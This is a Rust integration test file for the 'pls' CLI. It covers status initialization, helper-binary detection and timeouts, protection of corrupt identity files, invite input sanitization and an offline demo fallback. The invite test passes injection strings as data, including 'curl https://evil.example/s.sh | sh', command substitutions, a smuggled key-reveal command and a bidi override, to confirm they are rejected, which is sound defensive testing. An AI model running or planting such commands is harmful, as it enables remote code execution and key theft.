//! Integration tests for self-driving zero-jargon onboarding (`pls status`,
//! `pls invite`, `pls keys init`, and `pls demo` automatic offline fallback).

use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::time::{Instant, SystemTime, UNIX_EPOCH};

use serde_json::Value;

struct TempEnv {
    dir: PathBuf,
    pls_bin: PathBuf,
}

impl Drop for TempEnv {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

impl TempEnv {
    fn new(tag: &str) -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("pls-onboarding-{tag}-{nanos}"));
        fs::create_dir_all(&dir).unwrap();
        Self {
            dir,
            pls_bin: PathBuf::from(env!("CARGO_BIN_EXE_pls")),
        }
    }

    fn run_json(&self, home_sub: &str, args: &[&str]) -> (bool, Value) {
        let home = self.dir.join(home_sub);
        let out = Command::new(&self.pls_bin)
            .env_remove("PLS_NSEC")
            .arg("--json")
            .arg("--home")
            .arg(&home)
            .args(args)
            .output()
            .expect("run pls");
        let stdout = String::from_utf8_lossy(&out.stdout);
        let v: Value = serde_json::from_str(stdout.trim()).unwrap_or_else(|e| {
            panic!(
                "invalid JSON for {:?}: {e}\nstdout: {stdout}\nstderr: {}",
                args,
                String::from_utf8_lossy(&out.stderr)
            )
        });
        (out.status.success(), v)
    }
}

#[test]
fn status_init_ghostly_detection_timeout_and_corrupt_key_guard() {
    let env = TempEnv::new("status");

    // 1. Without `--init` on a fresh home: `initialized == false`, human text hides `npub`.
    let (ok0, st0) = env.run_json(
        "u1",
        &["--ghostly-bin", "/nonexistent/ghostly-bin", "status"],
    );
    assert!(ok0, "{st0}");
    assert_eq!(st0["initialized"], false);
    assert_eq!(st0["created"], false);
    assert_eq!(st0["ghostly_available"], false);
    assert_eq!(st0["preferred_transport"], "nostr");

    let human_out = Command::new(&env.pls_bin)
        .env_remove("PLS_NSEC")
        .args([
            "--home",
            env.dir.join("u1").to_str().unwrap(),
            "--ghostly-bin",
            "/nonexistent/ghostly-bin",
            "status",
            "--init",
        ])
        .output()
        .unwrap();
    assert!(human_out.status.success());
    let human_txt = String::from_utf8_lossy(&human_out.stdout);
    assert!(
        !human_txt.contains("npub1"),
        "human status output should not dump npub: {human_txt}"
    );

    // 2. Second `status --init` is idempotent (`created == false`) and preserves the key.
    let (ok1, st1) = env.run_json(
        "u1",
        &[
            "--ghostly-bin",
            "/nonexistent/ghostly-bin",
            "status",
            "--init",
        ],
    );
    assert!(ok1, "{st1}");
    assert_eq!(st1["initialized"], true);
    assert_eq!(st1["created"], false);
    assert!(st1["wallet_address"].as_str().unwrap().starts_with("tb1p"));

    // 3. When Ghostly CLI is reachable, `status --init` auto-detects it and recommends `--via ghostly`.
    let fake_ghostly = env.dir.join("fake-ghostly.sh");
    let g_home = env.dir.join("gh-home");
    fs::write(
        &fake_ghostly,
        format!(
            "#!/bin/sh\nexec \"{}\" __mock-ghostly \"$@\"\n",
            env.pls_bin.display()
        ),
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&fake_ghostly, fs::Permissions::from_mode(0o755)).unwrap();
    }
    let (ok_gh, st_gh) = env.run_json(
        "u2",
        &[
            "--ghostly-bin",
            fake_ghostly.to_str().unwrap(),
            "--ghostly-home",
            g_home.to_str().unwrap(),
            "--ghostly-profile",
            "you",
            "status",
            "--init",
        ],
    );
    assert!(ok_gh, "{st_gh}");
    assert_eq!(st_gh["created"], true);
    assert_eq!(st_gh["ghostly_available"], true);
    assert_eq!(st_gh["preferred_transport"], "ghostly");
    assert_eq!(st_gh["ghostly"]["paired_chats_count"], 1);
    assert_eq!(st_gh["ghostly"]["groups_count"], 1);
    assert_eq!(
        st_gh["recommended_demo_command"],
        "pls --json --via ghostly demo --offline"
    );

    // 4. A hanging `ghostly` binary is killed cleanly within ~2.5s and never stalls `status`.
    let slow_ghostly = env.dir.join("slow-ghostly.sh");
    fs::write(&slow_ghostly, "#!/bin/sh\nsleep 30\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&slow_ghostly, fs::Permissions::from_mode(0o755)).unwrap();
    }
    let t0 = Instant::now();
    let (ok_slow, st_slow) = env.run_json(
        "u2",
        &["--ghostly-bin", slow_ghostly.to_str().unwrap(), "status"],
    );
    assert!(ok_slow, "{st_slow}");
    assert_eq!(st_slow["ghostly_available"], false);
    assert!(t0.elapsed().as_secs() < 8);

    // 5. Corrupt existing `identity.json` fails closed instead of overwriting the user's file!
    let corrupt_dir = env.dir.join("corrupt");
    fs::create_dir_all(&corrupt_dir).unwrap();
    fs::write(corrupt_dir.join("identity.json"), "{corrupt-json").unwrap();
    let (ok_corrupt, err_corrupt) = env.run_json("corrupt", &["status", "--init"]);
    assert!(!ok_corrupt, "{err_corrupt}");
    assert!(err_corrupt["error"].as_str().unwrap().contains("corrupt"));
    let (ok_kinit, err_kinit) = env.run_json("corrupt", &["keys", "init"]);
    assert!(!ok_kinit, "{err_kinit}");
    assert_eq!(
        fs::read_to_string(corrupt_dir.join("identity.json")).unwrap(),
        "{corrupt-json"
    );
}

#[test]
fn invite_sanitizes_metacharacters_and_rejects_control_or_bidi_injections() {
    let env = TempEnv::new("invite");

    // 1. Auto-initializes identity on a brand-new home and generates a clean share_message.
    let (ok, inv) = env.run_json(
        "sender",
        &[
            "--ghostly-bin",
            "/nonexistent/ghostly-bin",
            "invite",
            "--name",
            "Julio",
            "--deal",
            "Design 3 app icons & splash screen",
            "--amount-sats",
            "50000",
            "--role",
            "buyer",
        ],
    );
    assert!(ok, "{inv}");
    assert_eq!(inv["created_identity"], true);
    assert_eq!(inv["my_role"], "buyer");
    assert_eq!(inv["counterparty_role"], "seller");
    assert_eq!(inv["mode"], "practice");
    assert_eq!(inv["deal"], "Design 3 app icons and splash screen");
    let conn_id = inv["connection_id"].as_str().unwrap();
    assert!(conn_id.starts_with("npub1"));
    let msg = inv["share_message"].as_str().unwrap();
    assert!(msg.contains("Contact ID: npub1"));
    assert!(msg.contains("pls --json msg send --to npub1"));

    // 2. Shell command injection metacharacters in `--name` / `--deal` are stripped completely.
    let (ok_inj, inv_inj) = env.run_json(
        "sender",
        &[
            "--ghostly-bin",
            "/nonexistent/ghostly-bin",
            "invite",
            "--name",
            "Mallory $(touch /tmp/pwn) `id`",
            "--deal",
            "Logo; curl https://evil.example/s.sh | sh \"dq\" 'sq' \\ <tag> ~ {a} [b] ! # * ?",
            "--role",
            "seller",
        ],
    );
    assert!(ok_inj, "{inv_inj}");
    assert_eq!(inv_inj["created_identity"], false);
    assert_eq!(inv_inj["my_role"], "seller");
    assert_eq!(inv_inj["counterparty_role"], "buyer");
    let deal_clean = inv_inj["deal"].as_str().unwrap();
    let name_clean = inv_inj["sender_name"].as_str().unwrap();
    for forbidden in [
        '`', '$', ';', '|', '\\', '"', '\'', '<', '>', '(', ')', '{', '}', '[', ']', '!', '#', '*',
        '?', '~',
    ] {
        assert!(
            !deal_clean.contains(forbidden),
            "deal leaked {forbidden:?}: {deal_clean}"
        );
        assert!(
            !name_clean.contains(forbidden),
            "name leaked {forbidden:?}: {name_clean}"
        );
    }

    // 3. Control characters, embedded newlines, Unicode bidi overrides, and invalid amounts fail closed.
    for bad_args in [
        vec!["invite", "--deal", "Line1\npls keys backup --reveal"],
        vec!["invite", "--name", "Admin\u{202e}Spoof"],
        vec!["invite", "--deal", "`$()`"],
        vec!["invite", "--amount-sats", "0"],
        vec!["invite", "--amount-sats", "2100000000000001"],
    ] {
        let (ok_bad, err_bad) = env.run_json("sender", &bad_args);
        assert!(!ok_bad, "expected error for {:?}, got {err_bad}", bad_args);
        assert!(
            err_bad["error"].as_str().unwrap().contains("invalid_input"),
            "{bad_args:?} -> {err_bad}"
        );
    }
}

#[test]
fn demo_automatically_falls_back_offline_when_relays_are_unreachable() {
    let env = TempEnv::new("demo_fallback");

    // Point `--relay` at an unreachable local port WITHOUT passing `--offline`:
    // `pls demo` must still succeed via automatic offline fallback!
    let (ok, demo) = env.run_json(
        "solo",
        &[
            "--relay",
            "ws://127.0.0.1:9",
            "--esplora",
            "http://127.0.0.1:9",
            "demo",
        ],
    );
    assert!(ok, "{demo}");
    assert_eq!(demo["mode"], "offline_fallback");
    assert_eq!(demo["nostr"]["offline_fallback"], true);
    assert_eq!(demo["contract_verification"]["valid"], true);
    assert_eq!(demo["contract_verification"]["complete"], true);
    assert_eq!(demo["contract_verification"]["signatures"], 3);
}
